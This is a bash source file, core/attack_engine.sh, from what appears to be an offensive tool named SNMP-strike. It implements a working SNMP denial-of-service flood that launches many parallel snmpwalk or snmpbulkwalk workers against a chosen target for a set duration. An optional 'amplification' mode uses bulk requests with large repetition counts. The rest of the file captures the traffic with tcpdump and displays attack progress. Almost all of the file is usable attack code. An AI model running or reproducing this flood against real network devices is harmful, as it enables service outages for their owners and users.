#!/bin/bash

# core/attack_engine.sh

# Authors: ransc0rp1on & 6umi1029

# Check if running on Arch Linux
if [ -f "/etc/arch-release" ]; then
    IS_ARCH=true
else
    IS_ARCH=false
fi

# Resolve this script's location so library paths work whether this file is
# sourced from snmp-strike.sh or executed directly.
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
PROJECT_DIR="$(cd "$SCRIPT_DIR/.." && pwd)"

source "$SCRIPT_DIR/../lib/terminal.sh"
source "$SCRIPT_DIR/../lib/network.sh"

# Global variables
ATTACK_PID=""
TCPDUMP_PID=""
TERMINAL_PID=""
ATTACK_RUNNING=false

# Function to launch SNMP flood attack
launch_snmp_flood() {
    local target=$1
    local community=$2
    local threads=$3
    local version=$4
    local duration=$5
    local amplification=$6
    local interface=$7

    # snmpbulkwalk only supports SNMPv2c/v3; fall back to snmpwalk for v1.
    if [ "$amplification" = "true" ] && [ "$version" = "1" ]; then
        warning_msg "Amplification requires SNMPv2c/v3 (snmpbulkwalk). Using SNMPv2c."
        version="2c"
    fi

    draw_header "SNMP DoS ATTACK"
    info_msg "Target: $target | Community: $community"
    info_msg "Threads: $threads | Duration: $duration seconds"
    info_msg "SNMP Version: $version | Amplification: $amplification"
    info_msg "Interface: $interface"

    # Start traffic capture
    mkdir -p "$PROJECT_DIR/outputs"
    local capture_file="$PROJECT_DIR/outputs/capture_$(date +%s).pcap"
    start_traffic_capture "$interface" "$capture_file"

    # Start terminal with real-time traffic visualization (if possible)
    start_traffic_visualization "$interface" "$target"

    # Start the flood in its own session/process group so every worker can be
    # stopped at once via the process-group id (ATTACK_PID).
    ATTACK_RUNNING=true

    export SNMP_TARGET="$target" SNMP_COMMUNITY="$community" SNMP_THREADS="$threads" \
           SNMP_VERSION="$version" SNMP_AMPLIFICATION="$amplification" SNMP_DURATION="$duration"

    setsid bash -c '
        end=$((SECONDS + SNMP_DURATION))
        pids=""
        for ((i=0; i<SNMP_THREADS; i++)); do
            (
                while [ "$SECONDS" -lt "$end" ]; do
                    if [ "$SNMP_AMPLIFICATION" = "true" ]; then
                        timeout 3 snmpbulkwalk -v "$SNMP_VERSION" -c "$SNMP_COMMUNITY" -Cn0 -Cr100 "$SNMP_TARGET" .1.3.6 >/dev/null 2>&1
                    else
                        timeout 3 snmpwalk -v "$SNMP_VERSION" -c "$SNMP_COMMUNITY" "$SNMP_TARGET" .1.3.6.1.2.1.1 >/dev/null 2>&1
                    fi
                done
            ) &
            pids="$pids $!"
        done
        wait $pids 2>/dev/null
    ' >/dev/null 2>&1 &

    ATTACK_PID=$!
    info_msg "Attack started with PID $ATTACK_PID"

    # Monitor attack
    monitor_attack "$duration" "$threads" "$target" "$capture_file"
}

# Function to start traffic capture
start_traffic_capture() {
    local interface=$1
    local output_file=$2

    # Check if interface exists
    if ! ip link show "$interface" &>/dev/null; then
        error_msg "Interface $interface not found!"
        return 1
    fi

    # Start tcpdump in background
    tcpdump -i "$interface" -w "$output_file" "udp port 161" >/dev/null 2>&1 &
    TCPDUMP_PID=$!
    info_msg "Traffic capture started (PID: $TCPDUMP_PID)"
    info_msg "Capturing to: $output_file"
    return 0
}

# Function to start traffic visualization (in a new terminal if available)
start_traffic_visualization() {
    local interface=$1
    local target=$2

    # Check if interface exists
    if ! ip link show "$interface" &>/dev/null; then
        error_msg "Interface $interface not found!"
        return 1
    fi

    # Only attempt a separate window when a graphical terminal is available.
    local terminals=("xterm" "gnome-terminal" "konsole" "terminator" "xfce4-terminal" "lxterminal" "alacritty")
    local found_terminal=""
    if [ -n "$DISPLAY" ]; then
        for term in "${terminals[@]}"; do
            if command -v "$term" &> /dev/null; then
                found_terminal="$term"
                break
            fi
        done
    fi

    if [ -z "$found_terminal" ]; then
        # No graphical terminal: rely on the attack monitor (which reads the
        # capture file) to show packet activity.
        TERMINAL_PID=""
        info_msg "Live traffic will be shown via the capture file in this terminal."
        return 0
    fi

    local cmd="echo 'SNMP-strike Traffic Visualization for $target (Ctrl+C to close)'; sudo tcpdump -i '$interface' -n 'udp port 161 and host $target'"

    case "$found_terminal" in
        "xterm")
            xterm -title "SNMP-strike Traffic Visualization" -e bash -c "$cmd" &
            ;;
        "gnome-terminal")
            gnome-terminal --title="SNMP-strike Traffic Visualization" -- bash -c "$cmd" &
            ;;
        "konsole")
            konsole --title "SNMP-strike Traffic Visualization" -e bash -c "$cmd" &
            ;;
        "terminator")
            terminator --title="SNMP-strike Traffic Visualization" -e bash -c "$cmd" &
            ;;
        "xfce4-terminal")
            xfce4-terminal --title="SNMP-strike Traffic Visualization" -e bash -c "$cmd" &
            ;;
        "lxterminal")
            lxterminal --title="SNMP-strike Traffic Visualization" -e bash -c "$cmd" &
            ;;
        "alacritty")
            alacritty --title "SNMP-strike Traffic Visualization" -e bash -c "$cmd" &
            ;;
    esac

    TERMINAL_PID=$!
    info_msg "Traffic visualization started in $found_terminal (PID: $TERMINAL_PID)"
    return 0
}

# Function to stop attack
stop_attack() {
    if [ "$ATTACK_RUNNING" = false ] && [ -z "$ATTACK_PID" ] && [ -z "$TCPDUMP_PID" ] && [ -z "$TERMINAL_PID" ]; then
        return 0
    fi

    ATTACK_RUNNING=false

    if [ -n "$ATTACK_PID" ]; then
        # Kill the whole process group (flood workers) started under this PID.
        kill -TERM -- "-$ATTACK_PID" 2>/dev/null
        kill -TERM "$ATTACK_PID" 2>/dev/null
        wait "$ATTACK_PID" 2>/dev/null
        ATTACK_PID=""
        success_msg "Attack stopped"
    fi

    if [ -n "$TCPDUMP_PID" ]; then
        kill -INT "$TCPDUMP_PID" 2>/dev/null
        wait "$TCPDUMP_PID" 2>/dev/null
        TCPDUMP_PID=""
        success_msg "Traffic capture stopped"
    fi

    if [ -n "$TERMINAL_PID" ]; then
        kill -TERM "$TERMINAL_PID" 2>/dev/null
        wait "$TERMINAL_PID" 2>/dev/null
        TERMINAL_PID=""
        success_msg "Traffic visualization stopped"
    fi

    # Safety net: reap any straggling SNMP/tcpdump children.
    pkill -f 'snmp(walk|bulkwalk)' 2>/dev/null || true
    pkill -f 'tcpdump -i.*udp port 161' 2>/dev/null || true
    return 0
}

# Function to monitor attack progress
monitor_attack() {
    local duration=$1
    local threads=$2
    local target=$3
    local capture_file=$4
    local start_time=$SECONDS
    local progress=0

    while [ "$progress" -lt 100 ] && [ "$ATTACK_RUNNING" = true ]; do
        elapsed=$((SECONDS - start_time))
        if [ "$duration" -gt 0 ]; then
            progress=$((elapsed * 100 / duration))
        else
            progress=100
        fi

        if [ "$progress" -gt 100 ]; then
            progress=100
        fi

        # Display progress
        clear
        draw_header "ATTACK IN PROGRESS"
        echo -e "  Target: ${CYAN}$target${NC}"
        echo -e "  Duration: ${YELLOW}$elapsed/$duration seconds${NC}"
        echo -e "  Estimated Packets Sent: ${GREEN}$((threads * elapsed * 10))${NC}"
        echo -e "  Capture File: ${BLUE}$capture_file${NC}"
        echo

        # Draw progress bar
        draw_bar_chart "$progress" 100 "Progress"

        # Show recent packets from capture file
        if [ -f "$capture_file" ] && [ "$elapsed" -gt 3 ]; then
            echo -e "\n${CYAN}Recent packets captured:${NC}"
            tcpdump -r "$capture_file" -n -c 5 "udp port 161" 2>/dev/null | \
            while read -r line; do
                echo -e "  ${YELLOW}$line${NC}"
            done
        fi

        sleep 1
    done

    # Clean up after completion
    if [ "$ATTACK_RUNNING" = true ]; then
        stop_attack
        success_msg "Attack completed successfully!"

        # Show capture file summary
        if [ -f "$capture_file" ]; then
            echo -e "\n${CYAN}Capture file summary:${NC}"
            local pkts
            pkts=$(tcpdump -r "$capture_file" -n "udp port 161" 2>/dev/null | wc -l)
            echo -e "  Total packets captured: ${GREEN}$pkts${NC}"
        fi
    fi
}

# Function to run DoS attack
run_dos_attack() {
    local target=$1
    local community=$2

    # Default parameters
    local threads=50
    local version="2c"
    local duration=60
    local amplification="false"
    local interface
    interface=$(get_default_interface)

    # User input
    echo -n "Number of threads [default: 50]: "
    read -r custom_threads
    [ -n "$custom_threads" ] && threads="$custom_threads"

    echo -n "SNMP version (1|2c) [default: 2c]: "
    read -r custom_version
    [ -n "$custom_version" ] && version="$custom_version"

    echo -n "Duration (seconds) [default: 60]: "
    read -r custom_duration
    [ -n "$custom_duration" ] && duration="$custom_duration"

    echo -n "Enable amplification? (y/n) [default: n]: "
    read -r amp_choice
    if [ "$amp_choice" = "y" ] || [ "$amp_choice" = "Y" ]; then
        amplification="true"
    fi

    echo -n "Network interface [default: $interface]: "
    read -r custom_interface
    [ -n "$custom_interface" ] && interface="$custom_interface"

    # Confirm action
    if ! confirm_action "Launch DoS attack against $target?"; then
        info_msg "Attack canceled"
        return
    fi

    # Check for required tools
    if ! command -v snmpwalk &> /dev/null; then
        if [ "$IS_ARCH" = true ]; then
            error_msg "snmpwalk not found. Install with: sudo pacman -S net-snmp"
        else
            error_msg "snmpwalk not found. Install with: sudo apt install snmp"
        fi
        return 1
    fi

    if ! command -v tcpdump &> /dev/null; then
        if [ "$IS_ARCH" = true ]; then
            error_msg "tcpdump not found. Install with: sudo pacman -S tcpdump"
        else
            error_msg "tcpdump not found. Install with: sudo apt install tcpdump"
        fi
        return 1
    fi

    # Launch attack
    launch_snmp_flood "$target" "$community" "$threads" "$version" "$duration" "$amplification" "$interface"
}

# Set trap to clean up on exit, but only when this file is executed directly
# (when sourced from snmp-strike.sh the parent's cleanup trap takes over).
if [[ "${BASH_SOURCE[0]}" == "${0}" ]]; then
    trap stop_attack EXIT INT TERM
fi
